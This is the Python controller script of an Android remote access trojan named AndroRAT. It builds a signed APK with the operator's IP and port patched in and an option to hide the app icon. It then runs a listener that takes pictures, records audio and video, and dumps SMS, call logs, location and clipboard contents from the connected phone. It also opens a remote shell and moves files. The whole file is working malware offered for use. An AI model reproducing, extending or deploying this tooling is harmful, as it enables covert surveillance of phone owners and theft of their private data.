#!/usr/bin/python
# -*- coding: utf-8 -*-

import sys
import os
import base64
import time
import binascii
import select
import pathlib
import platform
import re
from subprocess import PIPE, run
import socket
import threading
import itertools
import queue

sys.stdout.reconfigure(encoding='utf-8')

banner = ("\033[1m\033[91m" + r"""
                    _           _____         _______
    /\             | |         |  __ \     /\|__   __|
   /  \   _ __   __| |_ __ ___ | |__) |   /  \  | |   
  / /\ \ | '_ \ / _` | '__/ _ \|  _  /   / /\ \ | |   
 / ____ \| | | | (_| | | | (_) | | \ \  / ____ \| |   
/_/    \_\_| |_|\__,_|_|  \___/|_|  \_\/_/    \_\_|

                                       """ + "\033[93m- By karma9874\n")

pattern = '\"(\\d+\\.\\d+).*\"'

def stdOutput(type_=None):
    if type_=="error":col="31m";str="ERROR"
    if type_=="warning":col="33m";str="WARNING"
    if type_=="success":col="32m";str="SUCCESS"
    if type_ == "info":return "\033[1m[\033[33m\033[0m\033[1m\033[33mINFO\033[0m\033[1m] "
    message = "\033[1m[\033[31m\033[0m\033[1m\033["+col+str+"\033[0m\033[1m]\033[0m "
    return message


def animate(message):
    chars = "/—\\|"
    for char in chars:
        sys.stdout.write("\r"+stdOutput("info")+"\033[1m"+message+"\033[31m"+char+"\033[0m")
        time.sleep(.1)
        sys.stdout.flush()

def clearDirec():
    if(platform.system() == 'Windows'):
        clear = lambda: os.system('cls')
        direc = "\\"
    else:
        clear = lambda: os.system('clear')
        direc = "/"
    return clear,direc

clear,direc = clearDirec()
os.makedirs("Dumps", exist_ok=True)

def is_valid_ip(ip):
    m = re.match(r"^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$", ip)
    return bool(m) and all(map(lambda n: 0 <= int(n) <= 255, m.groups()))

def is_valid_port(port):
    i = 1 if port.isdigit() and len(port)>1  else  0
    return i

def execute(command):
    return run(command, stdout=PIPE, stderr=PIPE, universal_newlines=True, shell=isinstance(command, str))

def executeCMD(command,queue):
    result = run(command, stdout=PIPE, stderr=PIPE, universal_newlines=True, shell=isinstance(command, str))
    queue.put(result)
    return result


def getpwd(name):
	return os.getcwd()+direc+name;

def help():
    helper="""
    Usage:
    deviceInfo                 --> returns basic info of the device
    camList                    --> returns cameraID  
    takepic [cameraID]         --> Takes picture from camera
    startVideo [cameraID]      --> starts recording the video
    stopVideo                  --> stop recording the video and return the video file
    startAudio                 --> starts recording the audio
    stopAudio                  --> stop recording the audio
    getSMS [inbox|sent]        --> returns inbox sms or sent sms in a file 
    getCallLogs                --> returns call logs in a file
    shell                      --> starts a interactive shell of the device
    vibrate [number_of_times]  --> vibrate the device number of time
    getLocation                --> return the current location of the device
    getIP                      --> returns the ip of the device
    getSimDetails              --> returns the details of all sim of the device
    clear                      --> clears the screen
    getClipData                --> return the current saved text from the clipboard
    getMACAddress              --> returns the mac address of the device
    exit                       --> exit the interpreter
    """
    print(helper)

def getImage(client):
    print(stdOutput("info")+"\033[0mTaking Image")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    flag=0
    filename ="Dumps"+direc+"Image_"+timestr+'.jpg'
    imageBuffer=recvall(client) 
    imageBuffer = imageBuffer.strip().replace("END123","").strip()
    if imageBuffer=="":
        print(stdOutput("error")+"Unable to connect to the Camera\n")
        return
    with open(filename,'wb') as img:    
        try:
            imgdata = base64.b64decode(imageBuffer)
            img.write(imgdata)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\n")
        except binascii.Error as e:
            flag=1
            print(stdOutput("error")+"Not able to decode the Image\n")
    if flag == 1:
        os.remove(filename)

def readSMS(client,data):
    print(stdOutput("info")+"\033[0mGetting "+data+" SMS")
    msg = "start"
    timestr = time.strftime("%Y%m%d-%H%M%S")
    filename = "Dumps"+direc+data+"_"+timestr+'.txt'
    flag =0
    with open(filename, 'w',errors="ignore", encoding="utf-8") as txt:
        msg = recvall(client)
        try:
            txt.write(msg)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\n")
        except UnicodeDecodeError:
            flag = 1
            print(stdOutput("error")+"Unable to decode the SMS\n")
    if flag == 1:
    	os.remove(filename)

def getFile(filename,ext,data):
    fileData = "Dumps"+direc+filename+"."+ext
    flag=0
    with open(fileData, 'wb') as file:
        try:
            rawFile = base64.b64decode(data)
            file.write(rawFile)
            print(stdOutput("success")+"Succesfully Downloaded in \033[1m\033[32m"+getpwd(fileData)+"\n")
        except binascii.Error:
            flag=1
            print(stdOutput("error")+"Not able to decode the File")
    if flag == 1:
        os.remove(fileData)

def putFile(filename):
    data = open(filename, "rb").read()
    encoded = base64.b64encode(data)
    return encoded

def shell(client):
    msg = "start"
    command = "ad"
    while True:
        msg = recvallShell(client)
        if "getFile" in msg:
            msg=" "
            msg1 = recvall(client)
            msg1 = msg1.replace("\nEND123\n","")
            filedata = msg1.split("|_|")
            if len(filedata) == 3:
                getFile(filedata[0],filedata[1],filedata[2])
            else:
                print(stdOutput("error")+"Malformed file transfer")
            
        if "putFile" in msg:
            msg=" "
            sendingData=""
            parts = command.split(" ")
            filename = parts[1].strip() if len(parts) > 1 and command.startswith("put ") else ""
            if not filename:
                print(stdOutput("error")+"No file specified, use: put <filename>")
            else:
                file = pathlib.Path(filename)
                if file.is_file():
                    encoded_data = putFile(filename).decode("UTF-8")
                    filedata = filename.split(".")
                    sendingData+="putFile"+"<"+filedata[0]+"<"+filedata[1]+"<"+encoded_data+"END123\n"
                    client.send(sendingData.encode("UTF-8"))
                    print(stdOutput("success")+f"Succesfully Uploaded the file \033[32m{filedata[0]+'.'+filedata[1]} in /sdcard/temp/")
                else:
                    print(stdOutput("error")+"File not exist")

        if "Exiting" in msg:
            print("\033[1m\033[33m----------Exiting Shell----------\n")
            return
        msg = msg.split("\n")
        for i in msg[:-2]:
            print(i)   
        print(" ")
        command = input("\033[1m\033[36mandroid@shell:~$\033[0m \033[1m")
        command = command+"\n"
        if command.strip() == "clear":
            client.send("test\n".encode("UTF-8"))
            clear()
        else:
            client.send(command.encode("UTF-8"))        

def getLocation(sock):
    msg = "start"
    while True:
        msg = recvall(sock)
        msg = msg.split("\n")
        for i in msg[:-2]:
            print(i)   
        if("END123" in msg):
            return
        print(" ")     

def recvall(sock, max_bytes=64 * 1024 * 1024):
    buff=""
    data=""
    while "END123" not in data:
        try:
            chunk = sock.recv(4096)
        except OSError:
            break
        if not chunk:
            break
        data = chunk.decode("UTF-8","ignore")
        buff+=data
        if len(buff) > max_bytes:
            break
    return buff


def recvallShell(sock):
    buff=""
    data = ""
    ready = select.select([sock], [], [], 3)
    while "END123" not in data:
        if ready[0]:
            data = sock.recv(4096).decode("UTF-8","ignore")
            buff+=data
        else:
            buff="bogus"
            return buff
    return buff

def stopAudio(client):
    print(stdOutput("info")+"\033[0mDownloading Audio")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    data= ""
    flag =0
    data=recvall(client) 
    data = data.strip().replace("END123","").strip()
    filename = "Dumps"+direc+"Audio_"+timestr+".mp3"
    with open(filename, 'wb') as audio:
        try:
            audioData = base64.b64decode(data)
            audio.write(audioData)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename))
        except binascii.Error:
            flag=1
            print(stdOutput("error")+"Not able to decode the Audio File")
    print(" ")
    if flag == 1:
        os.remove(filename)


def stopVideo(client):
    print(stdOutput("info")+"\033[0mDownloading Video")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    data= ""
    flag=0
    data=recvall(client) 
    data = data.strip().replace("END123","").strip()
    filename = "Dumps"+direc+"Video_"+timestr+'.mp4' 
    with open(filename, 'wb') as video:
        try:
            videoData = base64.b64decode(data)
            video.write(videoData)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename))
        except binascii.Error:
            flag = 1
            print(stdOutput("error")+"Not able to decode the Video File\n")
    if flag == 1:
        os.remove("Video_"+timestr+'.mp4')

def callLogs(client):
    print(stdOutput("info")+"\033[0mGetting Call Logs")
    msg = "start"
    timestr = time.strftime("%Y%m%d-%H%M%S")
    msg = recvall(client)
    filename = "Dumps"+direc+"Call_Logs_"+timestr+'.txt'
    if "No call logs" in msg:
    	msg.split("\n")
    	print(msg.replace("END123","").strip())
    	print(" ")
    else:
    	with open(filename, 'w',errors="ignore", encoding="utf-8") as txt:
    		txt.write(msg)
    		txt.close()
    		print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\033[0m")
    		if not os.path.getsize(filename):
    			os.remove(filename)

def get_shell(ip,port):
    if not is_valid_ip(ip):
        print(stdOutput("error")+f"\033[1m Invalid IP address: {ip}");exit()
    if not str(port).isdigit() or not 1 <= int(port) <= 65535:
        print(stdOutput("error")+f"\033[1m Invalid port: {port}");exit()
    soc = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        # Restart the TCP server on exit
        soc.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        soc.bind((ip, int(port)))
    except Exception as e:
        print(stdOutput("error")+"\033[1m %s"%e);exit()

    soc.listen(2)
    print(banner)
    while True:
        que = queue.Queue()
        t = threading.Thread(target=connection_checker,args=[soc,que])
        t.daemon = True
        t.start()
        while t.is_alive(): animate("Waiting for Connections  ")
        t.join()
        conn, addr = que.get()
        clear()
        print("\033[1m\033[33mGot connection from \033[31m"+"".join(str(addr))+"\033[0m")
        print(" ")
        while True:
            msg = conn.recv(4024).decode("UTF-8")
            if(msg.strip() == "IMAGE"):
                getImage(conn)
            elif("readSMS" in msg.strip()):
                content = msg.strip().split(" ")
                data = content[1]
                readSMS(conn,data)
            elif(msg.strip() == "SHELL"):
                shell(conn)
            elif(msg.strip() == "getLocation"):
                getLocation(conn)
            elif(msg.strip() == "stopVideo123"):
                stopVideo(conn)
            elif(msg.strip() == "stopAudio"):
                stopAudio(conn)
            elif(msg.strip() == "callLogs"):
                callLogs(conn)
            elif(msg.strip() == "help"):
                help()
            else:
                print(stdOutput("error")+msg) if "Unknown Command" in msg else print("\033[1m"+msg) if "Hello there" in msg else print(msg)
            message_to_send = input("\033[1m\033[36mInterpreter:/> \033[0m")+"\n"
            conn.send(message_to_send.encode("UTF-8"))
            if message_to_send.strip() == "exit":
                print(" ")
                print("\033[1m\033[32m\t (∗ ･‿･)ﾉ゛\033[0m")
                sys.exit()
            if(message_to_send.strip() == "clear"):clear()


def connection_checker(socket,queue):
    conn, addr = socket.accept()
    queue.put([conn,addr])
    return conn,addr


def _find_config_smali():
    path = os.path.join("Compiled_apk", "smali", "com", "example", "reverseshell2", "config.smali")
    if os.path.isfile(path):
        return path
    for root, _, files in os.walk("Compiled_apk"):
        if "config.smali" in files and root.replace(os.sep, "/").endswith("com/example/reverseshell2"):
            return os.path.join(root, "config.smali")
    return path


def _replace_const_line(line, literal):
    stripped = line.strip()
    indent = line[:len(line) - len(line.lstrip())]
    if stripped.startswith("const-string") or stripped.startswith("const/4"):
        register = stripped.split(",")[0].split()[-1]
        opcode = stripped.split()[0]
        return indent + opcode + " " + register + ", " + literal
    return line


def patch_smali_config(ip, port, visible_icon=False):
    """Patch IP/port/icon into the decoded APK smali.

    Handles both the modern ``.field ... = value`` layout produced by recent
    Android Gradle Plugin/D8 versions and the legacy ``const`` + ``sput`` layout.
    Returns True when every value was written.
    """
    editor = _find_config_smali()
    if not os.path.isfile(editor):
        print(stdOutput("error") + "config.smali not found in Compiled_apk")
        return False
    with open(editor, "r", encoding="utf-8") as handle:
        lines = handle.readlines()

    def set_value(field_anchor, legacy_anchor, literal, legacy_literal):
        for index, line in enumerate(lines):
            stripped = line.strip()
            if field_anchor in line and stripped.startswith(".field") and "=" in line:
                prefix, _ = line.split("=", 1)
                lines[index] = prefix + "= " + literal + "\n"
                return True
        for index, line in enumerate(lines):
            if legacy_anchor in line and ("sput-object" in line or "sput-boolean" in line):
                for back in range(index - 1, -1, -1):
                    candidate = lines[back].strip()
                    if candidate.startswith("const-string") or candidate.startswith("const/4") or candidate.startswith("const "):
                        lines[back] = _replace_const_line(lines[back], legacy_literal) + "\n"
                        return True
        return False

    ok = True
    ok &= set_value("IP:Ljava/lang/String;", "config;->IP:Ljava/lang/String;", '"' + ip + '"', '"' + ip + '"')
    ok &= set_value("port:Ljava/lang/String;", "config;->port:Ljava/lang/String;", '"' + port + '"', '"' + port + '"')
    ok &= set_value("icon:Z", "config;->icon:Z", "false" if visible_icon else "true", "0x0" if visible_icon else "0x1")

    if ok:
        with open(editor, "w", encoding="utf-8") as handle:
            handle.writelines(lines)
    return bool(ok)


def build(ip,port,output,ngrok=False,ng=None,icon=None):
    if not is_valid_ip(ip):
        print(stdOutput("error")+"\033[1mInvalid IP address: "+ip)
        return
    if not str(port).isdigit() or not 1 <= int(port) <= 65535:
        print(stdOutput("error")+"\033[1mInvalid port: "+str(port))
        return
    if not patch_smali_config(ip, str(port), visible_icon=bool(icon)):
        print(stdOutput("error")+"\033[1mUnable to patch config.smali")
        return
    java_version = execute("java -version")
    if java_version.returncode: print(stdOutput("error")+"Java not installed or found");exit()
    print(stdOutput("info")+"\033[0mGenerating APK")
    outFileName = output if output else "karma.apk"
    if not outFileName.lower().endswith(".apk"):
        outFileName += ".apk"
    que = queue.Queue()
    t = threading.Thread(target=executeCMD,args=[["java","-jar","Jar_utils/apktool.jar","b","Compiled_apk","-o",outFileName],que],)
    t.start()
    while t.is_alive(): animate("Building APK ")
    t.join()
    print(" ")
    resOut = que.get()
    if not resOut.returncode:
        print(stdOutput("success")+"Successfully apk built in \033[1m\033[32m"+getpwd(outFileName)+"\033[0m")
        print(stdOutput("info")+"\033[0mSigning the apk")
        t = threading.Thread(target=executeCMD,args=[["java","-jar","Jar_utils/sign.jar","-a",outFileName,"--overwrite"],que],)
        t.start()
        while t.is_alive(): animate("Signing Apk ")
        t.join()
        print(" ")
        resOut = que.get()
        if not resOut.returncode:
            print(stdOutput("success")+"Successfully signed the apk \033[1m\033[32m"+outFileName+"\033[0m")
            if ngrok:
                clear()
                get_shell("0.0.0.0",8000) if not ng else get_shell("0.0.0.0",ng)
            print(" ")
        else:
            print("\r"+resOut.stderr)
            print(stdOutput("error")+"Signing Failed")
    else:
        print("\r"+resOut.stderr)
        print(stdOutput("error")+"Building Failed")
